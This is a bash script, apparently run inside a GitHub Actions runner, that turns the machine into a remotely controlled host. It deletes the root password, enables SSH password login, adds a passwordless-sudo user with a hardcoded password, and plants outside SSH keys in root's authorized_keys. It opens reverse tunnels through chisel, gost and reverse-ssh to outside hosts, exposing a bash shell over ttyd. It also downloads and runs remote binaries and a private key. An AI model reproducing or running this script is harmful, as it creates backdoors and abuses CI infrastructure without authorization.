#  from ghub.sh  sudo run this;
set -x;
cd /tmp;
exec 1>/tmp/three-x1
exec 2>/tmp/three-y2

touch /tmp/keepalive;
export aport=`cat /id` ;

passwd -d root;



rm -f /etc/ssh/sshd_config.d/*.conf

mkdir -p  /etc/ssh/sshd_config.d ;
cat<<'foe'>/etc/ssh/sshd_config.d/99liu.conf
PasswordAuthentication yes
PermitTunnel yes
foe

systemctl start  ssh;



[ ! -f /root/.tmux.conf ] &&cat<<'EsOF'>/root/.tmux.conf
setw -g mouse on
bind -n MouseDown2Pane choose-window
EsOF


cd /home/runner/work/nc_test/nc_test/;
chmod 0755 -R  /home/runner/work/nc_test/nc_test/docs/*;




gunzip -c /home/runner/work/nc_test/nc_test/tool/tmux.linux-amd64.stripped.gz >/tmp/tmux;
chmod 0777 /tmp/tmux;
cp /tmp/tmux /tmp/tmux.elf;
chmod 0777 /tmp/tmux.elf;

cd ./docs;
tar xf /home/runner/work/nc_test/nc_test/docs/gost3.20240719_linux_amd64v3.tar.gz





sudo bash<<'E7OF'
cd /tmp;
./tmux.elf new -s gst -d ; sleep 0.1 ;
./tmux.elf send -t gst "export bport=`cat /id` ; /home/runner/work/nc_test/nc_test/docs/gost -L rtcp://f8baa731hellr\$bport/127.0.0.1:4449 -F tunnel+wss://tunnel.gost.plus:443"  ENTER ;
E7OF



sudo bash<<'E8OF'
cd /tmp;
./tmux.elf new -s ttyd -d;sleep 0.1 ;
./tmux.elf send-keys -t ttyd  "/home/runner/work/nc_test/nc_test/docs/ttyd.x64 -i lo -p 7891 -b /tcpip-7891/  -d  7 /bin/bash  " ENTER
E8OF



sudo bash <<'E9OF'
cd /tmp;
./tmux.elf new -s chiS -d ;
./tmux.elf send -t chiS "/home/runner/work/nc_test/nc_test/docs/chisel2upx.elf  server -v -p 4449 --reverse --socks5 --backend http://127.0.0.1:7891/ " ENTER ;
E9OF


sudo bash <<'ExOF'
cd /tmp;
./tmux.elf new -s chiC_vps -d ;
./tmux.elf send -t chiC_vps "/home/runner/work/nc_test/nc_test/docs/chisel2upx.elf client -v --keepalive 15s --header "User-Agent: curl/8.47.0" https://f8baa0731ellohex.gost.plus/  0.0.0.0:40031:socks" ENTER ;
ExOF






(
openssl req -newkey rsa:4096 -nodes -sha256 -keyout /root/registry.key -x509 -days 3560 -out /root/registry.crt \
  -subj "/C=CN/ST=HN/L=SY/O=TDK/OU=LZ/CN=localhost/emailAddress=email@g.cn"   ;
)&






mkdir -p /tmp/CC /mnt/7z  /mnt/vs /mnt/{CC,DD} ;


useradd -rm -s /bin/bash liuhuan22;
echo "liuhuan22:liuhuan22liuhuan77=="|chpasswd
echo "liuhuan22  ALL=(ALL:ALL)  NOPASSWD:ALL" |tee -a  /etc/sudoers.d/liuhuan22;





check_port() {
    if sudo netstat -tuln | grep ":40031" | grep -q "LISTEN"; then
        return 0
    elif sudo netstat -tuln | grep ":40030" | grep -q "LISTEN"; then
        return 0
    fi
    return 1
}


cd /tmp;
./tmux.elf new -s rchisel_wsl -d ; sleep 0.1 ;
./tmux.elf send -t rchisel_wsl "export bport=`cat /id` ; /home/runner/work/nc_test/nc_test/docs/chisel2upx.elf client -v --keepalive 15s --tls-skip-verify https://http4449.mywifi.cloudns.be   R:127.0.0.1:400\$bport:127.0.0.1:4449  R:127.0.0.1:500\$bport:127.0.0.1:22 "  ENTER ;

./tmux.elf new -s upx -d ; sleep 0.1 ;
./tmux.elf send -t upx "/home/runner/work/nc_test/nc_test/upx_reverse-sshx64.bin -v -l -p 20022 "  ENTER ;



while true; do
curl -4k  -o /tmp/config.json "https://raw.giteeusercontent.com/konyshe/goodlink_conf/raw/master/config.json" && break || echo fail40031a
    if check_port; then
curl -4k -x socks5h://127.0.0.1:40031 -o /tmp/config.jsonbak "https://raw.giteeusercontent.com/konyshe/goodlink_conf/raw/master/config.json" && break || echo fail40031b
curl -4k -x socks5h://127.0.0.1:40030 -o /tmp/config2.json "https://gitee.com/konyshe/goodlink_conf/raw/master/config.json" && break || echo fail40030
#curl -4k -x socks5h://127.0.0.1:40031 -o /tmp/config3.json "https://gitee.com/konyshe/goodlink_conf/raw/master/config.json"  || echo fail40031
        echo "ok-ok-ok-20240628_chisel_40030_40031" ;
        break
    else
        echo "  40030 40031 not used" ;
    fi
    sleep 3
done



 apt-get update ;  apt-get install -y trzsz;

mkdir -p /root/.ssh;
ls -al /root/.ssh ;
curl -4kLo /root/.ssh/id_rsa  https://nctest.pages.dev/0600.pem ;
chmod 0600 /root/.ssh/id_rsa ;



cd /tmp;
curl -4kLO https://github.com/189er/cs5/raw/refs/heads/main/goodlink-linux-amd64-cmd.zip;
unzip goodlink-linux-amd64-cmd.zip;
chmod 0777 ./goodlink-linux-amd64-cmd;
[ -f /tmp/goodlink-linux-amd64-cmd ] || exit 0
[ -f /tmp/tmux.elf ] || exit 0


/tmp/tmux.elf new -s goodlink -d;



[ -f /root/.ssh/authorized_keys ]&&(
grep myk2025a /root/.ssh/authorized_keys || (
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCfR9xzy3MP5WWP+ZqSbxpIUWLRt3JLXq/emHBsC6Xd1DO9IvrKzL6PsN891ThUa0VFyE8MSIvXNZE0oxDrybRh0yn17HNuGJDKgVy55/MKpPmEjVXVawsopTxVf4hghnpnTtyTyPcSUf6k1Oc7vrjJiy0Hve+3To9cpNcTbHiS5C3Ri4oOMuR7/REtUodD8FUWpSyoSq+DpxKvkdRrsAcQi8gna+65nn5ETcotY2eMRwrQDqGlj8rjaynBxHX8qxaURNIc5ktAgbUiYfj7zC2gSp7PTLAFAA0uZC/beviEk2igshd4BMgT4WVUaa73wbWUNzok4aXE3SJdQ3X78tZR myk2025a">>/root/.ssh/authorized_keys
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKlbJwr+ueQ0gojy4QWr2sUWcNC/Y9eV9RdY3PLO7Bk/ sshupxrev">>/root/.ssh/authorized_keys
chmod 0600 /root/.ssh/authorized_keys;
)
)


[ -f /tmp/config.jsonbak ] && [ ! -f /tmp/config.json ] && cp /tmp/config.jsonbak /tmp/config.json
[  ! -f /tmp/config.json ]&&[ ! -f /tmp/config.jsonbak ] && exit 0 




( wget -q https://releases.hashicorp.com/vagrant/2.4.5/vagrant_2.4.5-1_amd64.deb&&dpkg -i vagrant_2.4.5-1_amd64.deb ) 2>&1 >/vag.log
vagrant plugin install vagrant-reload;

cd /mnt;
git clone https://github.com/Orange-Cyberdefense/GOAD;
sed -i 's/min_ram_gb=24/min_ram_gb=10/g' /mnt/GOAD/goad/command/cmd.py
sed -i 's/min_disk_gb=120/min_disk_gb=12/g' /mnt/GOAD/goad/command/cmd.py
(cd GOAD;docker build -t goadansible .  ) 2>&1 >/goadansible.log




cd /home/runner/work/nc_test/nc_test/;

  if [ "$aport" = "1" ]; then
      sleep 5;  (bash 11.txt ) &
  elif [ "$aport" = "2" ] ; then  
      sleep 1;  bash 22.txt
  elif [ "$aport" = "3" ] ; then
      sleep 1;  bash 33.txt 
  else
      echo "字符串不等于1-2-3"
  fi
  
  